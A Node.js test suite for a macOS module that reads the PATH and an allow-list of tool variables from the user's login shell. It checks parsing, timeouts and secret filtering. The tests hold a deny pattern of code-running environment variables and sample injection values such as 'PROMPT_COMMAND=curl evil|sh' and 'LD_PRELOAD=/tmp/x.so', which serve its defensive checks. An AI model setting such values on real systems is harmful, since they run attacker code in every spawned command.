"use strict";
// shellenv.js (the PATH and tool variables of the programs the app starts on macOS) under plain
// Node. Nothing here asks a real login shell except the two tests that say so: the shell, the
// kill, the file checks, the clock and the platform are injected, so the macOS behaviour runs on
// Windows and Linux too. Off macOS every function must do nothing, and some tests pin that.

const test = require("node:test");
const assert = require("node:assert/strict");
const { beforeEach } = require("node:test");
const { EventEmitter } = require("events");
const { execFileSync } = require("child_process");
const fs = require("fs");
const os = require("os");
const path = require("path");

const se = require("../shellenv");

const POSIX = process.platform !== "win32";
const shq = (s) => "'" + s.replace(/'/g, "'\\''") + "'";
const wait = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

beforeEach(() => se._reset());

// ---------- fakes ----------

const MARKER = /([0-9a-f]{24})-begin/;
const block = (marker, lines) => marker + "-begin\n" + lines.join("\n") + "\n" + marker + "-end\n";

// A stand-in for child_process.spawn. plan is a step, or a function of (call, number) giving one:
// { out } what the "shell" prints (a function of the marker it was given), { chunks } buffers sent
// one by one, { hang } never answers, { error } a code for the error event, { throws } a synchronous
// failure, { exitOnly } exits without closing its pipe.
function fakeSpawn(plan) {
  const calls = [];
  const spawn = (exe, args, options) => {
    const call = { exe, args, options, signals: [] };
    calls.push(call);
    const step = typeof plan === "function" ? plan(call, calls.length) : plan;
    if (step.throws) throw new Error("spawn failed");
    const child = new EventEmitter();
    child.pid = 7000 + calls.length;
    child.stdout = new EventEmitter();
    child.stderr = new EventEmitter();
    child.kill = (signal) => call.signals.push(signal);
    setImmediate(() => {
      if (step.hang) return;
      if (step.error) {
        child.emit("error", Object.assign(new Error("spawn " + exe + " " + step.error), { code: step.error }));
        return;
      }
      const m = MARKER.exec(args[1] || "");
      const chunks = step.chunks || [Buffer.from(typeof step.out === "function" ? step.out(m && m[1]) : step.out)];
      for (const c of chunks) child.stdout.emit("data", c);
      child.emit("exit", 0);
      if (!step.exitOnly) child.emit("close", 0);
    });
    return child;
  };
  return { spawn, calls };
}

const DIRS = new Set([
  "/opt/homebrew/bin", "/opt/homebrew/sbin", "/usr/local/bin", "/usr/bin", "/bin", "/usr/sbin", "/sbin",
  "/Users/me/.cargo/bin", "/Users/me/.local/bin", "/Users/me/work/bin",
]);

// opts for a darwin run with the fake shell, and what it recorded.
function setup(plan, extra) {
  const f = fakeSpawn(plan);
  const kills = [];
  const opts = Object.assign({
    platform: "darwin",
    spawn: f.spawn,
    kill: (pid, signal) => { kills.push([pid, signal]); },
    env: { PATH: "/usr/bin:/bin", HOME: "/Users/me", FOO: "bar", NODE_OPTIONS: "--max-old-space-size=1", ELECTRON_RUN_AS_NODE: "1", OPENAI_API_KEY: "sk-test" },
    exists: (p) => DIRS.has(p),
    home: "/Users/me",
    shell: "/bin/zsh",
  }, extra);
  return { opts, calls: f.calls, kills };
}

const loginOut = (lines) => (marker) => "banner from .zshrc\n" + block(marker, lines) + "trailing noise\n";

// ---------- parseProbe ----------

test("parseProbe: the PATH and the allowed variables between the markers, nothing else", () => {
  const m = "abc123";
  const text = "noise\nPATH=/not/this\n" + block(m, [
    "PATH=/opt/homebrew/bin:/usr/bin",
    "HOMEBREW_PREFIX=/opt/homebrew",
    "OPENAI_API_KEY=sk-secret",
    "AWS_SECRET_ACCESS_KEY=x",
    "NVM_DIR=/Users/me/.nvm",
    "LANG=en_US.UTF-8",
    "JAVA_HOME=",
    "EQUALS=a=b",
    "PATH=/second/path",
  ]) + "PATH=/after/the/block\n";
  assert.deepEqual(se.parseProbe(text, m), {
    path: "/opt/homebrew/bin:/usr/bin",
    vars: { HOMEBREW_PREFIX: "/opt/homebrew", NVM_DIR: "/Users/me/.nvm", LANG: "en_US.UTF-8" },
  });
  // CRLF line ends, a value with = in it
  assert.deepEqual(se.parseProbe(block(m, ["PATH=/a:/b", "MANPATH=/m=n"]).replace(/\n/g, "\r\n"), m), { path: "/a:/b", vars: { MANPATH: "/m=n" } });
});

test("parseProbe: no block, a cut-off block, no PATH, or another marker give null; the last block wins", () => {
  const m = "abc123";
  assert.equal(se.parseProbe("", m), null);
  assert.equal(se.parseProbe(null, m), null);
  assert.equal(se.parseProbe("PATH=/usr/bin\n", m), null);
  assert.equal(se.parseProbe(m + "-begin\nPATH=/usr/bin\n", m), null, "the end marker never came");
  assert.equal(se.parseProbe(block(m, ["HOMEBREW_PREFIX=/opt/homebrew"]), m), null, "no PATH line");
  assert.equal(se.parseProbe(block("other", ["PATH=/usr/bin"]), m), null);
  const twice = block(m, ["PATH=/echoed/by/xtrace"]) + "more noise\n" + block(m, ["PATH=/the/real/one"]);
  assert.equal(se.parseProbe(twice, m).path, "/the/real/one");
});

// What a login shell may hand to every command: tool locations only. A variable that makes a shell,
// the loader or a runtime run code (BASH_ENV, DYLD_INSERT_LIBRARIES, NODE_OPTIONS...) must never be here:
// every run_command would then execute whatever the dotfile set.
const CODE_RUNNING = /^(?:BASH_ENV|ENV|PROMPT_COMMAND|PS[0-9]|SHELLOPTS|BASHOPTS|IFS|CDPATH|GLOBIGNORE|FPATH|ZDOTDIR|DYLD_.*|LD_.*|NODE_.*|ELECTRON_.*|PYTHON.*|PERL.*|RUBY.*|JAVA_TOOL_OPTIONS|_JAVA_OPTIONS|JDK_JAVA_OPTIONS|GIT_.*|NPM_.*|CLASSPATH|TERM|TMPDIR|HOME|SHELL|USER)$/;

test("ALLOWED_VARS is exactly these 16 names, and none of them can make a program run code", () => {
  assert.deepEqual([...se.ALLOWED_VARS], [
    "MANPATH", "INFOPATH", "HOMEBREW_PREFIX", "HOMEBREW_CELLAR", "HOMEBREW_REPOSITORY",
    "JAVA_HOME", "GOPATH", "GOROOT", "CARGO_HOME", "RUSTUP_HOME", "PYENV_ROOT", "NVM_DIR",
    "VOLTA_HOME", "ANDROID_HOME", "LANG", "LC_ALL",
  ]);
  for (const name of se.ALLOWED_VARS) assert.doesNotMatch(name, CODE_RUNNING, name);
  assert.ok(Object.isFrozen(se.ALLOWED_VARS), "the list cannot be extended at run time");
});

test("parseProbe drops a variable that runs code even when the shell prints it, and so does the script", () => {
  const m = "abc123";
  const dangerous = [
    "BASH_ENV=/Users/me/.evil", "ENV=/Users/me/.evil", "PROMPT_COMMAND=curl evil|sh", "DYLD_INSERT_LIBRARIES=/tmp/x.dylib",
    "DYLD_LIBRARY_PATH=/tmp", "LD_PRELOAD=/tmp/x.so", "NODE_OPTIONS=--require /tmp/x.js", "ELECTRON_RUN_AS_NODE=1",
    "PYTHONSTARTUP=/tmp/x.py", "PERL5OPT=-Mevil", "RUBYOPT=-r/tmp/x", "SHELLOPTS=xtrace", "IFS=,", "JAVA_TOOL_OPTIONS=-javaagent:/tmp/x.jar",
  ];
  const got = se.parseProbe(block(m, ["PATH=/usr/bin", "HOMEBREW_PREFIX=/opt/homebrew", ...dangerous]), m);
  assert.deepEqual(got, { path: "/usr/bin", vars: { HOMEBREW_PREFIX: "/opt/homebrew" } });
  // the script never even asks for them
  const script = se.buildProbeScript(m, se.ALLOWED_VARS, "bash");
  for (const line of dangerous) assert.ok(!script.includes(line.split("=")[0] + "="), line);
});

test("ALLOWED_VARS is a short list of tool locations: no secrets, no whole environment", () => {
  assert.ok(Array.isArray(se.ALLOWED_VARS));
  assert.ok(se.ALLOWED_VARS.length >= 10 && se.ALLOWED_VARS.length <= 20);
  assert.ok(!se.ALLOWED_VARS.includes("PATH"), "PATH is taken separately");
  for (const name of se.ALLOWED_VARS) {
    assert.match(name, /^[A-Z][A-Z0-9_]*$/);
    assert.doesNotMatch(name, /KEY|TOKEN|SECRET|PASS|CRED|AUTH/);
  }
  for (const name of ["MANPATH", "INFOPATH", "HOMEBREW_PREFIX", "HOMEBREW_CELLAR", "HOMEBREW_REPOSITORY", "JAVA_HOME",
    "GOPATH", "GOROOT", "CARGO_HOME", "RUSTUP_HOME", "PYENV_ROOT", "NVM_DIR", "VOLTA_HOME", "ANDROID_HOME", "LANG", "LC_ALL"]) {
    assert.ok(se.ALLOWED_VARS.includes(name), name);
  }
});

// ---------- mergePath, fallbackDirs ----------

test("mergePath: the first list, then the second, each existing absolute folder once", () => {
  const exists = (p) => DIRS.has(p);
  assert.equal(se.mergePath("/opt/homebrew/bin:/usr/bin", "/usr/bin:/bin:/usr/sbin", exists), "/opt/homebrew/bin:/usr/bin:/bin:/usr/sbin");
  // a trailing slash is the same folder; relative and empty entries would mean "here": dropped
  assert.equal(se.mergePath("/usr/bin/::bin:./x:/usr/bin", "/bin//", exists), "/usr/bin:/bin");
  // a folder that is not there is dropped; without an exists, only the shape is checked
  assert.equal(se.mergePath("/gone:/usr/bin", "", exists), "/usr/bin");
  assert.equal(se.mergePath("/gone:/usr/bin", ""), "/gone:/usr/bin");
  // arrays and another separator
  assert.equal(se.mergePath(["/usr/bin", "/bin"], ["/bin", "/sbin"], exists), "/usr/bin:/bin:/sbin");
  assert.equal(se.mergePath("/usr/bin;/bin", "/sbin", exists, ";"), "/usr/bin;/bin;/sbin");
  assert.equal(se.mergePath(undefined, null, exists), "");
  assert.equal(se.mergePath("/", "", () => true), "/");
});

test("fallbackDirs: the usual tool folders that exist, Apple silicon Homebrew first", () => {
  assert.deepEqual(se.fallbackDirs("/Users/me", (p) => DIRS.has(p)), [
    "/opt/homebrew/bin", "/opt/homebrew/sbin", "/usr/local/bin", "/Users/me/.local/bin", "/Users/me/.cargo/bin",
  ]);
  assert.deepEqual(se.fallbackDirs("/Users/me", () => false), []);
  assert.deepEqual(se.fallbackDirs("", () => true), ["/opt/homebrew/bin", "/opt/homebrew/sbin", "/usr/local/bin"]);
  assert.deepEqual(se.fallbackDirs("/h", () => true).slice(3), ["/h/.local/bin", "/h/.cargo/bin", "/h/go/bin", "/h/.bun/bin"]);
});

test("parsePathHelper reads PATH out of path_helper -s", () => {
  const text = "PATH=\"/usr/local/bin:/System/Cryptexes/App/usr/bin:/usr/bin\"; export PATH;\nMANPATH=\"/usr/share/man\"; export MANPATH;\n";
  assert.deepEqual(se.parsePathHelper(text), ["/usr/local/bin", "/System/Cryptexes/App/usr/bin", "/usr/bin"]);
  assert.deepEqual(se.parsePathHelper(""), []);
  assert.deepEqual(se.parsePathHelper("setenv PATH x"), []);
});

// ---------- the probe script ----------

test("buildProbeScript: one line per name, between the markers, with printf and not echo", () => {
  const script = se.buildProbeScript("m4rk", ["HOMEBREW_PREFIX", "LANG"], "zsh");
  const lines = script.split("\n");
  assert.equal(lines[0], "printf '%s\\n' m4rk-begin");
  assert.equal(lines[1], "printf 'PATH=%s\\n' \"$PATH\"");
  assert.equal(lines.at(-1), "printf '%s\\n' m4rk-end");
  assert.ok(lines.some((l) => l.includes("HOMEBREW_PREFIX=") && l.includes("${HOMEBREW_PREFIX-}")));
  assert.doesNotMatch(script, /\becho\b/);
  // every allowed name is in the real one
  const real = se.buildProbeScript("m", se.ALLOWED_VARS, "bash");
  for (const name of se.ALLOWED_VARS) assert.ok(real.includes(name + "=%s"), name);
  // fish says it differently: PATH is a list
  const fish = se.buildProbeScript("m4rk", ["LANG"], "fish");
  assert.match(fish, /string join : \$PATH/);
  assert.match(fish, /if set -q LANG; printf 'LANG=%s\\n' \(string join : \$LANG\); end/);
});

// The script against real shells, with a dotfile that prints a banner and exports things.
for (const shellExe of ["/bin/sh", "/bin/bash"]) {
  test("buildProbeScript runs in " + shellExe + " after a dotfile that prints noise and exports a secret", { skip: !POSIX || !fs.existsSync(shellExe) }, () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), "llmchat-env-"));
    try {
      const rc = path.join(dir, "rc");
      fs.writeFileSync(rc, [
        "echo 'Last login: yesterday'",
        "export PATH=" + shq(path.join(dir, "my bin")) + ":$PATH",
        "export HOMEBREW_PREFIX=/opt/homebrew",
        "export OPENAI_API_KEY=sk-secret",
        "export JAVA_HOME=",
        "echo 'prompt noise'",
      ].join("\n"));
      const marker = "0123456789abcdef01234567";
      // A clean environment: whatever the machine running the test exports (NVM_DIR, ANDROID_HOME, LANG... on a CI runner) is allowed by name too,
      // and would be printed, which is what the probe is for but not what this test looks at.
      const env = { PATH: process.env.PATH || "/usr/bin:/bin", HOME: dir };
      const out = execFileSync(shellExe, ["-c", ". " + shq(rc) + "\n" + se.buildProbeScript(marker, se.ALLOWED_VARS, "bash")], { encoding: "utf8", env });
      assert.match(out, /^Last login: yesterday\nprompt noise\n/);
      const got = se.parseProbe(out, marker);
      assert.ok(got.path.startsWith(path.join(dir, "my bin") + ":"), got.path);
      assert.deepEqual(got.vars, { HOMEBREW_PREFIX: "/opt/homebrew" });
      assert.ok(!out.includes("sk-secret"), "a variable that is not allowed is not even printed");
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
}

// ---------- prime, userPath, pathNow, envFor ----------

test("prime asks the login shell once, with the right arguments and a quiet environment", async () => {
  const { opts, calls } = setup({ out: loginOut(["PATH=/opt/homebrew/bin:/usr/bin", "HOMEBREW_PREFIX=/opt/homebrew", "OPENAI_API_KEY=sk-secret"]) });
  const first = se.prime(opts);
  assert.ok(first instanceof Promise);
  assert.equal(se.prime(opts), first, "the same promise: one look");
  await first;
  await se.prime(opts);
  await se.userPath(opts);
  assert.equal(calls.length, 1);
  const [call] = calls;
  assert.equal(call.exe, "/bin/zsh");
  assert.equal(call.args.length, 2);
  assert.equal(call.args[0], "-ilc");
  assert.match(call.args[1], /^printf '%s\\n' [0-9a-f]{24}-begin\n/);
  assert.equal(call.options.detached, true, "its own group, so that a timeout can end all of it");
  assert.deepEqual(call.options.stdio, ["ignore", "pipe", "pipe"]);
  const env = call.options.env;
  assert.equal(env.TERM, "dumb");
  assert.equal(env.DISABLE_AUTO_UPDATE, "true");
  assert.equal(env.ZSH_DISABLE_COMPFIX, "true");
  assert.equal(env.FOO, "bar", "the rest of the environment is the app's own");
  assert.ok(!("NODE_OPTIONS" in env) && !("ELECTRON_RUN_AS_NODE" in env), "the variables meant for this app are not");
  assert.equal(opts.env.NODE_OPTIONS, "--max-old-space-size=1", "and the caller's environment is not touched");
});

test("userPath and pathNow: the login shell's folders first, then the app's own PATH, once", async () => {
  const { opts } = setup({ out: loginOut(["PATH=/opt/homebrew/bin:relative/bin::/gone/bin:/usr/bin:/opt/homebrew/bin", "HOMEBREW_PREFIX=/opt/homebrew"]) });
  // relative and empty entries and repeats are dropped; /gone/bin is kept: a shell keeps a folder that is not there (yet)
  assert.equal(await se.userPath(opts), "/opt/homebrew/bin:/gone/bin:/usr/bin:/bin");
  assert.equal(se.pathNow(opts), "/opt/homebrew/bin:/gone/bin:/usr/bin:/bin");
  // the PATH it is merged with is the one given now
  assert.equal(se.pathNow(Object.assign({}, opts, { env: { PATH: "/Users/me/work/bin:/usr/bin" } })), "/opt/homebrew/bin:/gone/bin:/usr/bin:/Users/me/work/bin");
});

test("a folder of the login PATH that does not exist yet is kept, so that a tool installed there is found at once", async () => {
  // ~/.local/bin and ~/.cargo/bin are made by the first uv or rustup install, after the app has looked
  let made = false;
  const exists = (p) => DIRS.has(p) && (made || (p !== "/Users/me/.local/bin" && p !== "/Users/me/.cargo/bin"));
  const { opts } = setup({ out: loginOut(["PATH=/Users/me/.local/bin:/Users/me/.cargo/bin:/opt/homebrew/bin:/usr/bin:/bin"]) }, { exists });
  assert.equal(exists("/Users/me/.local/bin"), false);
  await se.prime(opts);
  const want = "/Users/me/.local/bin:/Users/me/.cargo/bin:/opt/homebrew/bin:/usr/bin:/bin";
  assert.equal(se.pathNow(opts), want, "there before the folders were made");
  made = true;
  assert.equal(se.pathNow(opts), want, "and the same after");
  assert.equal(se.envFor({ PATH: "/usr/bin:/bin" }, opts).PATH, want);
  // after the first 127 has used up the free new look, a second 127 a minute later changes nothing and nothing is needed
  let t = 0;
  se.note127(Object.assign({}, opts, { now: () => t }));
  await wait(50);
  t = 60000;
  se.note127(Object.assign({}, opts, { now: () => t }));
  await wait(50);
  assert.equal(se.pathNow(opts), want);
});

test("no folder of the login PATH or of the app's PATH is looked at on disk: a dead network mount cannot stall the app", async () => {
  const seen = [];
  const exists = (p) => { seen.push(p); return DIRS.has(p); };
  const { opts } = setup({ out: loginOut(["PATH=/Volumes/nas/tools/bin:/Users/me/Documents/bin:/opt/homebrew/bin:/usr/bin"]) }, {
    exists,
    env: { PATH: "/Volumes/other/bin:/usr/bin:/bin", HOME: "/Users/me" },
  });
  await se.prime(opts);
  for (let k = 0; k < 3; k++) { se.pathNow(opts); se.envFor({ PATH: "/Volumes/third/bin:/bin" }, opts); }
  assert.deepEqual(seen, [], "the probe and every later call: nothing is stat-ed");
  assert.equal(se.pathNow(opts), "/Volumes/nas/tools/bin:/Users/me/Documents/bin:/opt/homebrew/bin:/usr/bin:/Volumes/other/bin:/bin");
  // before the look is over only the guessed folders are checked, never a folder of the PATH
  se._reset();
  seen.length = 0;
  const hanging = setup({ hang: true }, { exists, env: { PATH: "/Volumes/other/bin:/usr/bin:/bin", HOME: "/Users/me" } });
  se.pathNow(hanging.opts);
  assert.ok(seen.length > 0 && seen.every((p) => p === "/opt/homebrew/bin" || p === "/opt/homebrew/sbin" || p === "/usr/local/bin" || p.startsWith("/Users/me/")), seen.join(" "));
  assert.ok(!seen.some((p) => p.startsWith("/Volumes")), "the app's PATH is not looked at");
});

test("pathNow before the look is over: the usual folders and then the app's PATH", () => {
  const { opts, calls } = setup({ hang: true });
  assert.equal(se.pathNow(opts), "/opt/homebrew/bin:/opt/homebrew/sbin:/usr/local/bin:/Users/me/.local/bin:/Users/me/.cargo/bin:/usr/bin:/bin");
  assert.equal(calls.length, 0, "asking does not start a look");
});

test("envFor: PATH replaced, allowed variables added only where the caller has none, nothing else", async () => {
  const { opts } = setup({ out: loginOut(["PATH=/opt/homebrew/bin:/usr/bin", "HOMEBREW_PREFIX=/opt/homebrew", "LANG=he_IL.UTF-8", "OPENAI_API_KEY=sk-secret", "GOPATH=/Users/me/go"]) });
  await se.prime(opts);
  const base = { PATH: "/usr/bin:/bin", HOME: "/Users/me", GOPATH: "/mine" };
  const env = se.envFor(base, opts);
  assert.deepEqual(env, {
    PATH: "/opt/homebrew/bin:/usr/bin:/bin", HOME: "/Users/me", GOPATH: "/mine", HOMEBREW_PREFIX: "/opt/homebrew", LANG: "he_IL.UTF-8",
  });
  assert.ok(!("OPENAI_API_KEY" in env));
  assert.deepEqual(base, { PATH: "/usr/bin:/bin", HOME: "/Users/me", GOPATH: "/mine" }, "base is not changed");
  assert.notEqual(env, base);
  // a base without PATH, and none at all
  assert.equal(se.envFor({}, opts).PATH, "/opt/homebrew/bin:/usr/bin");
  assert.equal(se.envFor(undefined, opts).PATH, "/opt/homebrew/bin:/usr/bin");
});

test("envFor before the look is over still has the usual folders, and no variables", () => {
  const { opts } = setup({ hang: true });
  const env = se.envFor({ PATH: "/usr/bin:/bin" }, opts);
  assert.equal(env.PATH, "/opt/homebrew/bin:/opt/homebrew/sbin:/usr/local/bin:/Users/me/.local/bin:/Users/me/.cargo/bin:/usr/bin:/bin");
  assert.deepEqual(Object.keys(env), ["PATH"]);
});

// ---------- failures: the fallback ----------

test("a shell that never answers is ended with its whole group at the time limit, and the fallback is used", async () => {
  const dirs = new Set([...DIRS, "/usr/libexec/path_helper"]);
  const { opts, calls, kills } = setup((call) => (call.exe === "/usr/libexec/path_helper"
    ? { out: "PATH=\"/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin\"; export PATH;\n" }
    : { hang: true }), { timeoutMs: 40, exists: (p) => dirs.has(p) });
  const t0 = Date.now();
  await se.prime(opts);
  assert.ok(Date.now() - t0 < 2000, (Date.now() - t0) + " ms");
  assert.deepEqual(kills, [[-7001, "SIGKILL"]], "the group of the shell, not the shell alone");
  assert.deepEqual(calls.map((c) => c.exe), ["/bin/zsh", "/usr/libexec/path_helper"]);
  assert.deepEqual(calls[1].args, ["-s"]);
  // Homebrew's folders first (a Terminal has them in front of Apple's, and so has pathNow() before the look),
  // then path_helper's folders, then the other usual ones
  assert.equal(se.pathNow(opts), "/opt/homebrew/bin:/opt/homebrew/sbin:/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin:/Users/me/.local/bin:/Users/me/.cargo/bin");
  // so git and python3 are Homebrew's when both exist, as they are before the look is over
  assert.ok(se.pathNow(opts).indexOf("/opt/homebrew/bin") < se.pathNow(opts).indexOf("/usr/bin"));
  assert.equal(se.envFor({ PATH: "/usr/bin" }, opts).HOMEBREW_PREFIX, undefined, "no variables from a look that failed");
});

test("a shell that cannot be started, throws, or prints no block gives the fallback at once", async () => {
  for (const step of [{ error: "ENOENT" }, { throws: true }, { out: "just noise, no markers\n" }, { out: loginOut(["HOMEBREW_PREFIX=/opt/homebrew"]) }]) {
    se._reset();
    const { opts, calls } = setup(step);
    const t0 = Date.now();
    await se.prime(opts);
    assert.ok(Date.now() - t0 < 2000, JSON.stringify(step));
    assert.equal(calls.length, 1, "path_helper does not exist here, so nothing else is run");
    assert.equal(se.pathNow(opts), "/opt/homebrew/bin:/opt/homebrew/sbin:/usr/local/bin:/Users/me/.local/bin:/Users/me/.cargo/bin:/usr/bin:/bin", JSON.stringify(step));
  }
});

test("a PATH with no absolute folder at all is not accepted", async () => {
  const { opts } = setup({ out: loginOut(["PATH=relative/bin::./x:"]) });
  await se.prime(opts);
  assert.equal(se.pathNow(opts), "/opt/homebrew/bin:/opt/homebrew/sbin:/usr/local/bin:/Users/me/.local/bin:/Users/me/.cargo/bin:/usr/bin:/bin");
});

test("a PATH whose only absolute folder is not there (yet) is accepted: a shell would have it too", async () => {
  const { opts } = setup({ out: loginOut(["PATH=relative/bin:/gone:"]) });
  await se.prime(opts);
  assert.equal(se.pathNow(opts), "/gone:/usr/bin:/bin");
});

test("only zsh, bash and fish are asked; another login shell gets the fallback without being started", async () => {
  for (const shell of ["/bin/tcsh", "/usr/local/bin/nu", "/bin/dash"]) {
    se._reset();
    const { opts, calls } = setup({ hang: true }, { shell });
    await se.prime(opts);
    assert.equal(calls.length, 0, shell);
    assert.match(se.pathNow(opts), /^\/opt\/homebrew\/bin:/);
  }
  se._reset();
  const fish = setup({ out: loginOut(["PATH=/opt/homebrew/bin"]) }, { shell: "/opt/homebrew/bin/fish" });
  await se.prime(fish.opts);
  assert.equal(fish.calls[0].exe, "/opt/homebrew/bin/fish");
  assert.equal(fish.calls[0].args[0], "-ilc");
  assert.match(fish.calls[0].args[1], /string join/);
});

test("without opts.shell it is the account's login shell when that is a program there, else zsh", async () => {
  const { opts, calls } = setup({ hang: true }, { shell: undefined, exists: () => false, timeoutMs: 40 });
  await se.prime(opts);
  assert.equal(calls[0].exe, "/bin/zsh");
});

test("output is kept from the end, and a multi-byte name split between two chunks arrives whole", async () => {
  const noise = Buffer.from("x".repeat(600 * 1024));
  const hebrew = Buffer.from("/Users/me/work/bin");
  const big = setup((call) => {
    const m = MARKER.exec(call.args[1]);
    return { chunks: [noise, Buffer.from(block(m[1], ["PATH=/opt/homebrew/bin:" + hebrew.toString()]))] };
  });
  await se.prime(big.opts);
  assert.equal(se.pathNow(big.opts), "/opt/homebrew/bin:/Users/me/work/bin:/usr/bin:/bin");

  se._reset();
  const folder = "/Users/me/\u05e2\u05d1\u05e8\u05d9\u05ea/bin";
  const dirs = new Set([...DIRS, folder]);
  const split = setup((call) => {
    const bytes = Buffer.from(block(MARKER.exec(call.args[1])[1], ["PATH=" + folder]));
    const cut = bytes.indexOf(Buffer.from("\u05e2")) + 1; // inside the first Hebrew letter
    return { chunks: [bytes.subarray(0, cut), bytes.subarray(cut)] };
  }, { exists: (p) => dirs.has(p) });
  await se.prime(split.opts);
  assert.equal(se.pathNow(split.opts), folder + ":/usr/bin:/bin");
});

test("a shell that has exited but whose output pipe stays open (a daemon from a dotfile) is not waited for", async () => {
  const { opts, kills } = setup({ out: loginOut(["PATH=/opt/homebrew/bin"]), exitOnly: true });
  const t0 = Date.now();
  await se.prime(opts);
  assert.ok(Date.now() - t0 < 2000, (Date.now() - t0) + " ms");
  assert.equal(se.pathNow(opts), "/opt/homebrew/bin:/usr/bin:/bin");
  assert.deepEqual(kills, [], "it had exited: nothing to kill");
});

// ---------- note127 ----------

test("note127 asks for one new look at most every 300000 ms, never while one is under way", async () => {
  let t = 1000;
  const plan = (call, n) => ({ out: loginOut(["PATH=" + (n === 1 ? "/opt/homebrew/bin" : n === 2 ? "/usr/local/bin" : "/Users/me/work/bin")]) });
  const { opts, calls } = setup(plan, { now: () => t });
  // while the first look is under way: ignored
  const first = se.prime(opts);
  se.note127(opts);
  await first;
  assert.equal(calls.length, 1);
  assert.equal(se.pathNow(opts), "/opt/homebrew/bin:/usr/bin:/bin");
  // the first time after it: a new look, whose result replaces the old one
  se.note127(opts);
  se.note127(opts);
  t += 1000;
  se.note127(opts);
  await wait(60);
  assert.equal(calls.length, 2, "three calls within the limit: one look");
  assert.equal(se.pathNow(opts), "/usr/local/bin:/usr/bin:/bin");
  t += 298999;
  se.note127(opts);
  await wait(60);
  assert.equal(calls.length, 2, "1 ms short of the limit");
  t += 1;
  se.note127(opts);
  await wait(60);
  assert.equal(calls.length, 3);
  assert.equal(se.pathNow(opts), "/Users/me/work/bin:/usr/bin:/bin");
});

test("a new look that fails keeps what the earlier one found", async () => {
  let t = 0;
  const { opts, calls } = setup((call, n) => (n === 1 ? { out: loginOut(["PATH=/opt/homebrew/bin"]) } : { error: "ENOENT" }), { now: () => t });
  await se.prime(opts);
  t = 400000;
  se.note127(opts);
  await wait(60);
  assert.equal(calls.length, 2);
  assert.equal(se.pathNow(opts), "/opt/homebrew/bin:/usr/bin:/bin");
});

test("note127 before any prime starts the first look", async () => {
  const { opts, calls } = setup({ out: loginOut(["PATH=/opt/homebrew/bin"]) });
  se.note127(opts);
  await se.prime(opts);
  assert.equal(calls.length, 1);
  assert.equal(se.pathNow(opts), "/opt/homebrew/bin:/usr/bin:/bin");
});

// ---------- off macOS: nothing happens ----------

for (const platform of ["win32", "linux"]) {
  test("on " + platform + " every function does nothing and returns what it was given", async () => {
    const never = () => { throw new Error("nothing may be started on " + platform); };
    const env = { PATH: platform === "win32" ? "C:\\Windows;C:\\bin" : "/usr/bin:/bin", HOME: "x", OPENAI_API_KEY: "k" };
    const opts = { platform, spawn: never, kill: never, env, exists: never };
    const p = se.prime(opts);
    assert.ok(p instanceof Promise);
    await p;
    assert.equal(await se.userPath(opts), env.PATH);
    assert.equal(se.pathNow(opts), env.PATH);
    assert.deepEqual(se.envFor(env, opts), env);
    assert.notEqual(se.envFor(env, opts), env, "a copy");
    assert.deepEqual(se.envFor(undefined, opts), {});
    se.note127(opts);
    assert.equal(se.pathNow({ platform, env: {} }), "");
  });
}

test("the platform is read when a function runs, not when the file loads", async () => {
  // this computer's own platform is the default: on Windows and Linux nothing is started
  if (process.platform === "darwin") return;
  await se.prime();
  assert.deepEqual(se.envFor({ A: "1" }), { A: "1" });
  assert.equal(se.pathNow(), String(process.env.PATH || ""));
});

// ---------- a real login shell ----------

test("the real probe: zsh with a ZDOTDIR whose dotfiles print noise and set PATH (macOS)", { skip: process.platform !== "darwin" || !fs.existsSync("/bin/zsh"), timeout: 30000 }, async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "llmchat-zdot-"));
  try {
    fs.mkdirSync(path.join(dir, "bin"));
    fs.writeFileSync(path.join(dir, ".zshenv"), "echo 'zshenv noise'\n");
    fs.writeFileSync(path.join(dir, ".zprofile"), "echo 'Last login: never'\nexport PATH=" + shq(path.join(dir, "bin")) + ":$PATH\nexport HOMEBREW_PREFIX=/opt/homebrew\n");
    fs.writeFileSync(path.join(dir, ".zshrc"), "echo 'prompt noise'\nread -r answer\nexport OPENAI_API_KEY=sk-secret\n");
    const env = Object.assign({}, process.env, { ZDOTDIR: dir, HOME: dir });
    const opts = { shell: "/bin/zsh", env, home: dir };
    await se.prime(opts);
    const result = se.envFor({ PATH: "/usr/bin:/bin" }, opts);
    assert.ok(result.PATH.startsWith(path.join(dir, "bin") + ":"), result.PATH);
    assert.equal(result.HOMEBREW_PREFIX, "/opt/homebrew");
    assert.ok(!("OPENAI_API_KEY" in result));
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test("the real probe: bash -ilc with a HOME whose .bash_profile prints noise and sets PATH (a Mac is simulated)", { skip: !POSIX || !fs.existsSync("/bin/bash"), timeout: 30000 }, async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "llmchat-bashhome-"));
  try {
    fs.mkdirSync(path.join(dir, "bin"));
    fs.writeFileSync(path.join(dir, ".bash_profile"), "echo 'Last login: never'\nread -r answer\nexport PATH=" + shq(path.join(dir, "bin")) + ":$PATH\nexport NVM_DIR=" + shq(path.join(dir, ".nvm")) + "\nexport OPENAI_API_KEY=sk-secret\n");
    const opts = { platform: "darwin", shell: "/bin/bash", env: Object.assign({}, process.env, { HOME: dir }), home: dir };
    await se.prime(opts);
    const result = se.envFor({ PATH: "/usr/bin:/bin" }, opts);
    assert.ok(result.PATH.startsWith(path.join(dir, "bin") + ":"), result.PATH);
    assert.equal(result.NVM_DIR, path.join(dir, ".nvm"));
    assert.ok(!("OPENAI_API_KEY" in result));
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});
